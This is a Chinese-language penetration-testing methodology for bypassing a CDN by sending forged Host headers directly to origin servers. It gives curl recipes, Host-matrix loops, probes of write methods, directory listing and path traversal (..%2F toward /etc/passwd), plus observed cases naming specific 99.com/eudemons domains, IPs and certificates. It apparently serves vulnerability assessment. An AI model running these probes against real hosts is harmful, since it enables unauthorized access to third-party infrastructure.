# CDN 源站未做回源访问控制 → 伪造业务 Host 直连源站 IP 取文件

## 0. 适用面与判据总览

场景：CDN 分发域名（CloudFront / Cloudflare / 自建）解析到边缘 IP，而其**源站域名（origin）也公开解析到公网 IP**，
源站 nginx 纯静态功能，**不做任何回源侧校验**：
- 无边缘 CIDR / IP 白名单
- 无 CloudFront 共享密钥头（X-Origin-Verify / custom origin header）
- 无 Referer 校验
- 无 mTLS / 无签名 URL 校验

结果：任何公网客户端把 Host 伪造成该站业务域名，即可直连源站取文件。CDN 侧的缓存策略、WAF、路径限制、限速全部失效。

**两种常见子形态，结论都成立，只是判据写法不同：**

| 源站 Host 行为 | 含义 | 是否成立 |
|---|---|---|
| 任意 Host（含不存在域名/空 Host）都 200 | 无 server_name 限制 | 成立 |
| 只有业务域名/内部等价域名 200，其它 → nginx 默认 403 小页（约 146B，或 548B 带组织错误页） | 有 server_name 白名单，但**仍无回源密钥/CIDR/Referer/mTLS** | 成立（伪造业务 Host 即可） |

> 关键区分：`server_name` 白名单是"虚拟主机路由"，不是"回源保护"。
> 判断回源保护是否存在，看的是**有没有 CDN 侧才能提供的凭证**，不是看任意 Host 是否放行。

**定级取决于写面**：写方法全 405 + 目录列举 403 + 路径穿越 400 ⇒ 影响上限「只读直连公开文件」= low。
出现任一写/列举/穿越阳面再升级评估。

## 1. 前置条件

- 源站域名（示例：hw-cdn-eugame-resource.99.com）或内部等价域名（示例：hsimages.99.com）的 A 记录公开可查
- 源站 80/443 对公网开放
- 知道该 vhost 接受的业务 Host（通常就是对外分发域名）
- 无需任何凭据、无需会话；任意出口 IP 均可

## 2. 复现步骤

```bash
ORIGIN_HOST="hw-cdn-eugame-resource.99.com"    # 源站域名（解析到源站 IP 的那个）
ORIGIN_IP="8.208.103.25"                      # 源站 IP
CDN_DOMAIN="download.example.com"             # 对外分发域名（= 源站接受的 Host）
FILE="/test.rar"                              # 一个已知存在的静态文件
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
```

### 2.1 拿源站 IP（证明源站未隐藏）

```bash
nslookup "$ORIGIN_HOST"     # 或 dig +short / host
dig +short "$CDN_DOMAIN"    # 对照：应看到 CNAME 到 *.cloudfront.net 之类的边缘
```

期望：源站域名返回单一公网 IP；CDN 域名返回 CNAME 到边缘。
若源站域名也解析到 CDN 段内的多 IP，说明该子域也挂了 CDN —— 换子域，或从 DNS 历史 /
证书透明（crt.sh）/ 证书 SAN 反查里找那个真正走源站的子域。

**另一条高价值线索**：更新/下载链路上常出现 `SrcDomain` / `SrcIP` 字段、历史 DNS、或已下线域名的残留记录。
「域名已 NXDOMAIN ≠ 源站已下线」，此时直接用残留 IP 打上一批已知更新域作 Host，往往仍能回源命中。

### 2.2 基线（源站存活、静态服务、目录不列举）

```bash
curl -sS --noproxy '*' -o /dev/null -D - "http://$ORIGIN_IP/" -H "Host: $CDN_DOMAIN" -A "$UA"
```

期望：`403 Forbidden` + `Server: nginx`（+ 本例的 `X-Nd-Cache`）。这是 autoindex off 的正常表现，不是"打不通"。

> 不要用 `Host: 127.0.0.1` 做命中判断——那会路由到 default server，响应不可比。

### 2.3 关键一步：伪造业务 Host 直取文件

```bash
# Host 用该站业务域名，且不带任何回源校验头
curl -sS --noproxy '*' -o /dev/null -D - "http://$ORIGIN_IP$FILE" \
     -H "Host: $CDN_DOMAIN" -A "$UA"
```

期望：`200 OK` + 真实 `Content-Length` + `Last-Modified` + `ETag`。

再做 **Host 矩阵**（至少 5 组：业务域名 / 内部等价域名 / 无关子域 / localhost / 空 Host / 纯 IP）：

```bash
for h in "$CDN_DOMAIN" "internal-alias.example.com" "localhost" "randomnonexist.invalid" ""; do
  printf '[%-30s] ' "${h:-<empty>}"
  curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "https://$ORIGIN_IP$FILE" \
       ${h:+-H "Host: $h"} -A "$UA"
done
```

解读：
- 全部 200 且字节数一致 ⇒ 无 server_name 限制，无回源密钥头。
- 仅业务域名/内部等价域名为 200，其余为 `403` + 约 146B（或 548B）的 nginx 默认页 ⇒ **有 server_name 白名单，但仍无回源校验**，结论依旧成立。
- 所有 Host 都 403 ⇒ 先确认文件路径是否真实存在，再考虑源站是否真的加了回源凭证（看是否要求某个 header）。

### 2.4 与 CDN 侧对照（把"另一台机器"排除掉，最硬的一步）

```bash
curl -sSI --noproxy '*' "https://$CDN_DOMAIN$FILE" | egrep -i 'etag|last-modified|via|x-cache|server|content-length'
```

期望：`etag` / `last-modified` 与 2.3 完全一致，响应头带
`via: 1.1 ...cloudfront.net (CloudFront)`（或 `cf-ray` / `x-cache` 等边缘标记）。

> nginx 的 ETag = `"<mtime-hex>:<size-hex>"`（CloudFront 可能改写格式），对同一文件稳定。
> ETag 一致 = 两边的确是同一个后端文件，这比对 IP 归属、对证书都要可信。

**动态错误页补充判据**（403/404 页面没有 ETag 时用）：

```bash
# 根路径 403 页
curl -sk "https://$ORIGIN_IP/" -H "Host: $CDN_DOMAIN" -o /tmp/o403.html -w 'origin %{http_code} %{size_download}\n'
curl -sk "https://$CDN_DOMAIN/" -o /tmp/c403.html -w 'cdn    %{http_code} %{size_download}\n'
md5sum /tmp/o403.html /tmp/c403.html      # 相同 md5 ⇒ 同一后端

# 不存在的文件 404 页
curl -sk "https://$ORIGIN_IP/nosuchfile.jpg" -H "Host: $CDN_DOMAIN" -o /tmp/o404.html -w 'origin %{http_code} %{size_download}\n'
curl -sk "https://$CDN_DOMAIN/nosuchfile.jpg" -o /tmp/c404.html -w 'cdn    %{http_code} %{size_download}\n'
md5sum /tmp/o404.html /tmp/c404.html
```

**TLS 证书归属判据**（证明这个 IP 是谁家的、且不是 CDN 边缘）：

```bash
openssl s_client -connect "$ORIGIN_IP:443" -servername "$CDN_DOMAIN" </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```

期望：OV/EV 证书的 `subject` 含真实公司名（`O=...`），SAN 为该组织的通配域（如 `*.brand.com`），
签发者为公共 CA（GlobalSign / DigiCert 等）。若这是 CloudFront/Cloudflare 边缘，证书会属于 CDN 厂商而不是业务方。
⇒ 通配 OV 证书 + 按任意 SNI 应答 = 自家源站单 default vhost。

### 2.5 取源站上 CDN 侧未暴露的资源

```bash
# 源站证书常不匹配（CDN 泛域名），故 -k；也可先打 http
curl -sk --noproxy '*' "https://$ORIGIN_IP/<path>/<file>" -o /dev/null \
     -w "%{http_code}/%{size_download}\n"
```

优先试：`version.dat`、更新清单、客户端安装包（`/en_my/xzq/<build>/client.exe`）、
遗留归档（`test.rar` / `backup.*` / `ssl.*` / `nginx.*`）。

### 2.6 边界确认（决定定级，必做）

```bash
# 写面
for m in PUT DELETE OPTIONS TRACE PATCH; do
  curl -s -o /dev/null -w "$m %{http_code}\n" -X "$m" \
       "http://$ORIGIN_IP/paxtest.txt" -H "Host: $CDN_DOMAIN" --data 'pax' -A "$UA"
done

# 目录列举
for d in / /test/ /en_my/ /en_my/xzq/; do
  curl -s -o /dev/null -w "$d %{http_code} %{size_download}\n" \
       "http://$ORIGIN_IP$d" -H "Host: $CDN_DOMAIN" -A "$UA"
done

# 路径穿越（注意 --path-as-is，否则 curl 自己归一化）
curl -s -o /dev/null -w "trav %{http_code} %{size_download}\n" --path-as-is \
     "http://$ORIGIN_IP/en_my/..%2F..%2F..%2Fetc%2Fpasswd" -H "Host: $CDN_DOMAIN" -A "$UA"
```

## 3. 判据

| 结论 | 条件 |
|---|---|
| **成立：源站无回源访问控制、可绕过 CDN** | 2.3 用业务 Host 返回 200，且 2.4 的 ETag/Last-Modified（或 403/404 页 md5）与分发侧完全一致 |
| **成立（Host 白名单分支）** | 2.3 Host 矩阵显示只有业务域名 200、其它 403/146B；无任何回源密钥头 ⇒ 仍成立，影响同上 |
| **归属确证（加分项，非必需）** | 2.4 的 TLS 检查返回业务方 OV 通配证书（O= 真实公司名） |
| **仅只读（low）** | 2.6 写方法全 405、目录全 403、穿越 400 |
| **可升级（medium+）** | 2.6 任一项阳性（可写 / 可列举 / 可穿越），再评估投毒与任意文件读取 |

## 4. 常见失败原因（别误判）

1. **本地 HTTP 代理按 Host 分流**：用 `Host: 某域名` 打 `http://IP` 时，代理可能按 Host 把它转给了别的主机，
   造成"命中源站"假象。必须 `--noproxy '*'`，或用 `-w '%{remote_ip}'` 核对真实对端。
   若执行机没有直连出口，就显式让代理 CONNECT 到 `IP:443`：URL 直接写 `https://IP/...` + `-H "Host: ..."`。
2. **`--resolve` 在代理后面常被忽略**：curl 会把 CONNECT 的域名交给代理解析，映射不生效，表现为 `000`/连接失败。
   此时不要再用 `--resolve host:443:IP`，改回 `https://IP/` + Host 头（SNI 为 IP，源站若无 default server 会 403/146）。
3. **只改 Host 不改 URL 域名**：curl 仍走 DNS 解析原域名，实际没打到 IP。要用 IP 形式 URL，或 `--resolve`（仅限无代理直连）。
4. **HTTPS 直连 IP 时 SNI = IP**：nginx 无对应 server block 会返回默认页或 403/146；这不代表文件取不到，看的是带正确 Host 的响应。
5. **Host 全 403 就以为不通**：先确认源站是否有 server_name 白名单（试业务域名/内部等价域名），并确认文件在该 vhost 下真实存在。
6. **ETag 不一致 / Content-Length 不同**：命中的不是同一后端（多源站、多机房、灰度）。换文件、换路径多试几组再下结论。
7. **403 就以为不通**：源站根目录 403 是正常配置；判据看的是具体文件的 200 + Content-Length。
8. **80 与 443 行为不同**：有的 vhost 只在 443 挂 server_name，80 上返回 403/146 或直接不通，属正常。
9. **把 CDN 错误页当成源站页**：经 CDN 的 403 会带 `x-cache: Error from cloudfront`；直连时没有该头。md5 相同才说明是同源。

## 5. 实际观测样例

### 实例 A（download 分发 / http 80）

- `nslookup hw-cdn-eugame-resource.99.com` → `8.208.103.25`
- 直连任意 Host：`GET /test.rar` → `200 / 29857`，`ETag: "69f08592-74a1"`，`Last-Modified: Tue, 28 Apr 2026 10:01:54 GMT`，`X-Nd-Cache: 176`
- 经 CDN：`HEAD https://download.eudemons.com/test.rar` → `etag: "69f08592-74a1"`，`last-modified` 相同，`via: 1.1 ...cloudfront.net (CloudFront)` ⇒ 同一后端
- Host 矩阵 12 组：`/test.rar` 一律 200/29857，`/` 一律 403/548 ⇒ 无 server_name 限制
- 全量构建目录可直读：`/en_my/xzq/2121/eudemons9000001.exe` → 200/9219808；`/en_my/version.dat` → 200/4（`2903`）
- 边界：PUT/DELETE/OPTIONS/TRACE/PATCH → 405/552；`/test/`、`/en_my/`、`/en_my/xzq/` → 403；`..%2F` 穿越 → 400/150
  ⇒ 无写面、无列举、无任意文件读取，暴露内容均为公开静态文件，定 **low**

### 实例 B（hsimages 分发 / https 443，Host 白名单分支）

- `dig +short hsimages.99.com` → `47.90.174.29`；`dig +short hsimages.eudemons.com` → `d135obuzzekfn.cloudfront.net`（CNAME）
- 经 CDN：`GET /account/eo/tqpassport_03.jpg` → `200 / 590`，`Etag: "0ec9c5b759d21:0"`，
  `Via: 1.1 ...cloudfront.net (CloudFront)`，`X-Cache: Hit from cloudfront`，`X-Nd-Cache: 176`，`X-Powered-By: ASP.NET`
- 直连源站（代理 CONNECT `47.90.174.29:443`，SNI=IP，`Host: hsimages.eudemons.com`）→ `200 / 590`，同 ETag，
  无 `Via`/`X-Cache`，md5 `ef1e819ab0387e4f2dc0061a2324fa10` 与 CDN 版逐字节一致
- Host 矩阵（443，文件固定）：
  - `hsimages.99.com` / `hsimages.eudemons.com` → `200 / 590`（白名单内）
  - `www.eudemons.com` / `account.eudemons.com` / `randomnonexist.invalid` / `localhost` / `47.90.174.29` / 空 Host → `403 / 146`（nginx 默认 403 页）
  - ⇒ 有 server_name 白名单，但无任何回源密钥/CIDR/Referer/mTLS
- 错误页指纹：源站根 `403 / 1157`、CDN 根 `403 / 1157`，md5 同为 `3456787d74068618f7e4835bb4f3f4a9`；
  不存在文件两侧均 `404 / 1163`，md5 同为 `8363acaeab9cbb099b59b78a44127ca6` ⇒ 同一后端
- 80 端口：`GET /account/eo/tqpassport_03.jpg` 带业务 Host → `403 / 146`（该 vhost 仅 443 生效）
- 边界：PUT/DELETE/TRACE → 405、PATCH → 404、OPTIONS → 200/0；`/account/`、`/account/eo/` → 403/1157；`..%2F` → 400/150
  ⇒ 只读，定 **low**

### 实例 C（Android 微端更新树 / https 443，单 default vhost + version.dat 4 字节 oracle）

- `dig +short update10-eoht.99.com` → `d3qq3x6oxzdya0.cloudfront.net`（CloudFront 边缘）
- 经 CDN：`GET /EOht/android/1672/version.dat` → `HTTP/2 200`，`content-length: 4`，`server: nginx`，
  `etag: "6ae9bfdb-4"`，`last-modified: Tue, 03 Nov 2026 11:04:59 GMT`，`x-cache: Miss from cloudfront`，
  `x-amz-cf-pop: HKG62-P1`；body `1672`，md5 `2451041557a22145b3701b0184109cab`
- 直连源站：`curl -sk -H "Host: update10-eoht.99.com" https://43.153.30.193/EOht/android/1672/version.dat`
  → `HTTP/1.1 200`，`Content-Length: 4`，同 `ETag`、同 `Last-Modified`、同 body、同 md5，
  **无** `x-cache` / `x-amz-cf-pop`（确证未经过 CDN）
- 第二组（排除单文件兜底）：`/EOht/android/1669/version.dat` 两侧均 `200 / 4B`，
  md5 `cdf1035c34ec380218a8cc9a43d438f9`，`ETag: "6acf1b6e-4"`
- 错误页对照：直连 `GET /` → `403 / 548B`，md5 `4b074b0b59693fa9f94fb71b175fb187`；
  CDN 同路径 `403 / 548B` 同 md5（`x-cache: Error from cloudfront`）⇒ 同一后端
- TLS 归属：`openssl s_client -connect 43.153.30.193:443 -servername update10-eoht.99.com`
  → issuer `GlobalSign RSA OV SSL CA 2018`，subject `O=福建网龙计算机网络信息技术有限公司, CN=*.99.com`，
  SAN `*.99.com, www.99.com, 99.com` ⇒ 该 IP 属 99.com 体系、按 SNI 回通配证书，非 CloudFront 边缘
- 边界：`/EOht/` → 403（无目录列举）、`/EOht/android/1672.zip` → 404（无包清单）、无管理/API 路径、写面未开放
  ⇒ 仅暴露公开静态更新文件，未取得超出 CDN 的任何数据或凭据，定 **low**
- 附加情报：同一 IP 上的 `update11-eoht.99.com` 已在 DNS 侧 NXDOMAIN（历史 SrcDomain 与 SrcIP 同指本源站）
  ⇒ 「域名下线 ≠ 源站下线」，源站 IP 会长期存活，值得单独记账并在后续复用
